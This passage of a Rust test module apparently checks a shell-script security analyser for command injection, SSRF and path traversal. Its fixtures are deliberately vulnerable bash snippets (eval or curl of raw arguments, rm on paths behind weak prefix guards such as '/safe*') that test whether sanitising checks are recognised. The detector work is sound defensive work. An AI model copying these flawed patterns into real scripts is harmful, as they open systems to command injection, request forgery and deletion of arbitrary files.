            assert_eq!(path_findings(&src), 1, "{case}");
        }
    }

    #[test]
    fn literal_allowlist_clears_command_injection_but_prefix_does_not() {
        let literal =
            "f() {\n  case \"$1\" in start|stop) ;; *) exit 1 ;; esac\n  eval \"$1\"\n}\n";
        assert!(run(literal, &command_injection_spec()).is_empty());
        let prefix =
            "f() {\n  [[ \"$1\" == /opt/app/* && \"$1\" != *..* ]] || exit 1\n  eval \"$1\"\n}\n";
        assert_eq!(run(prefix, &command_injection_spec()).len(), 1);
    }

    #[test]
    fn url_prefix_and_literal_allowlist_clear_ssrf() {
        let case = "f() {\n  case \"$1\" in https://example.com/*) ;; *) exit 1 ;; esac\n  curl \"$1\"\n}\n";
        assert!(run(case, &ssrf_spec()).is_empty());
        let literal = "f() {\n  case \"$1\" in https://a.test/x|https://b.test/y) ;; *) exit 1 ;; esac\n  curl \"$1\"\n}\n";
        assert!(run(literal, &ssrf_spec()).is_empty());
        let test = "[[ \"$1\" == https://example.com/* ]] || exit 1\ncurl \"$1\"\n";
        assert!(run(test, &ssrf_spec()).is_empty());
    }

    #[test]
    fn weak_url_prefixes_still_report_ssrf() {
        for pat in [
            "https://example.com*",
            "https://example.com/*|https://*",
            "https://*",
            "http*",
        ] {
            let src = format!(
                "f() {{\n  case \"$1\" in {pat}) ;; *) exit 1 ;; esac\n  curl \"$1\"\n}}\n"
            );
            assert_eq!(run(&src, &ssrf_spec()).len(), 1, "{pat}");
        }
        // a path prefix is not a host restriction
        let src =
            "f() {\n  [[ \"$1\" == /tmp/x/* && \"$1\" != *..* ]] || exit 1\n  curl \"$1\"\n}\n";
        assert_eq!(run(src, &ssrf_spec()).len(), 1);
    }

    // ── realpath / readlink -f followed by a fixed-prefix check (#1045 item 3) ──

    #[test]
    fn realpath_then_prefix_check_clears_path_taint() {
        for src in [
            "f() {\n  p=$(realpath -- \"$1\")\n  case \"$p\" in /safe/dir/*) ;; *) return 1 ;; esac\n  rm -- \"$p\"\n}\n",
            "f() {\n  p=$(realpath -- \"$1\")\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n",
            "f() {\n  local p\n  p=\"$(readlink -f -- \"$1\")\"\n  [[ \"$p\" == /safe/* ]] || exit 1\n  cat \"$p\"\n}\n",
            "f() {\n  local p=$(readlink -f \"$1\")\n  if [[ \"$p\" != /safe/* ]]; then exit 1; fi\n  cp \"$p\" /tmp/out\n}\n",
            "f() {\n  p=`realpath -m \"$1\"` || return 1\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n",
            "f() {\n  p=$(readlink -fq \"$1\")\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n",
            "p=$(realpath \"$1\")\n[[ \"$p\" == /safe/* ]] || exit 1\nrm -- \"$p\"\n",
        ] {
            assert_eq!(path_findings(src), 0, "{src}");
        }
    }

    #[test]
    fn realpath_without_a_prefix_check_still_reports() {
        for src in [
            "f() {\n  p=$(realpath -- \"$1\")\n  rm -- \"$p\"\n}\n",
            "f() {\n  p=$(readlink -f \"$1\")\n  rm -- \"$p\"\n}\n",
        ] {
            assert_eq!(path_findings(src), 1, "{src}");
        }
    }

    #[test]
    fn realpath_with_the_check_on_another_variable_still_reports() {
        for src in [
            "f() {\n  p=$(realpath -- \"$1\")\n  [[ \"$q\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n",
            "f() {\n  p=$(realpath -- \"$1\")\n  [[ \"$1\" == /safe/* ]] || return 1\n  rm -- \"$1\"\n}\n",
        ] {
            assert_eq!(path_findings(src), 1, "{src}");
        }
    }

    #[test]
    fn non_anchored_or_weak_checks_on_a_resolved_path_still_report() {
        for guard in [
            // substring, not a prefix
            "[[ \"$p\" == *safe/dir/* ]] || return 1",
            "[[ \"$p\" == *\"/safe/\"* ]] || return 1",
            "[[ \"$p\" =~ /safe/ ]] || return 1",
            "case \"$p\" in */safe/*) ;; *) return 1 ;; esac",
            // no trailing slash: /safe-evil/x passes
            "[[ \"$p\" == /safe* ]] || return 1",
            // the prefix sits in a variable
            "[[ \"$p\" == \"$BASE\"/* ]] || return 1",
            // the reject branch does not stop
            "[[ \"$p\" == /safe/* ]] || echo bad",
        ] {
            let src = format!("f() {{\n  p=$(realpath -- \"$1\")\n  {guard}\n  rm -- \"$p\"\n}}\n");
            assert_eq!(path_findings(&src), 1, "{guard}");
        }
    }

    #[test]
    fn readlink_without_canonicalize_or_with_rewritten_output_still_reports() {
        for resolver in [
            // follows one link only, and `..` stays
            "readlink \"$1\"",
            "readlink -- \"$1\"",
            "readlink -n \"$1\"",
            // lexical only: a symlink inside the prefix still escapes
            "realpath -s \"$1\"",
            "realpath --no-symlinks \"$1\"",
            // relative output cannot match an absolute prefix and is not a proof
            "realpath --relative-to=/ \"$1\"",
            // two operands, a pipeline and an unknown command
            "realpath \"$1\" \"$2\"",
            "realpath \"$1\" | head -n1",
            "dirname \"$1\"",
        ] {
            let src = format!(
                "f() {{\n  p=$({resolver})\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}}\n"
            );
            assert_eq!(path_findings(&src), 1, "{resolver}");
        }
        // text around the substitution is not the resolver's output
        let prefixed = "f() {\n  p=\"x$(realpath \"$1\")\"\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n";
        assert_eq!(path_findings(prefixed), 1);
    }

    #[test]
    fn a_resolved_path_is_forgotten_after_another_write() {
        for between in [
            "p=\"$2\"",
            "p=\"$p/../x\"",
            "read -r p",
            "if [ -n \"$X\" ]; then p=\"$2\"; fi",
            "for p in \"$2\"; do :; done",
        ] {
            let src = format!(
                "f() {{\n  p=$(realpath -- \"$1\")\n  {between}\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}}\n"
            );
            assert_eq!(path_findings(&src), 1, "{between}");
        }
        // an assignment in one branch is not proof that every path resolved
        let conditional = "f() {\n  if [ -n \"$X\" ]; then p=$(realpath -- \"$1\"); else p=\"$1\"; fi\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n";
        assert_eq!(path_findings(conditional), 1);
        let reverse = "f() {\n  if [ -n \"$X\" ]; then p=\"$1\"; else p=$(realpath -- \"$1\"); fi\n  [[ \"$p\" == /safe/* ]] || return 1\n  rm -- \"$p\"\n}\n";
        assert_eq!(path_findings(reverse), 1);
    }

    #[test]
    fn a_resolved_path_prefix_never_clears_command_execution_or_ssrf() {
        let eval = "f() {\n  p=$(realpath -- \"$1\")\n  [[ \"$p\" == /safe/* ]] || exit 1\n  eval \"$p\"\n}\n";
        assert_eq!(run(eval, &command_injection_spec()).len(), 1);
        let url = "f() {\n  p=$(realpath -- \"$1\")\n  [[ \"$p\" == /safe/* ]] || exit 1\n  curl \"$p\"\n}\n";
        assert_eq!(run(url, &ssrf_spec()).len(), 1);
    }
}
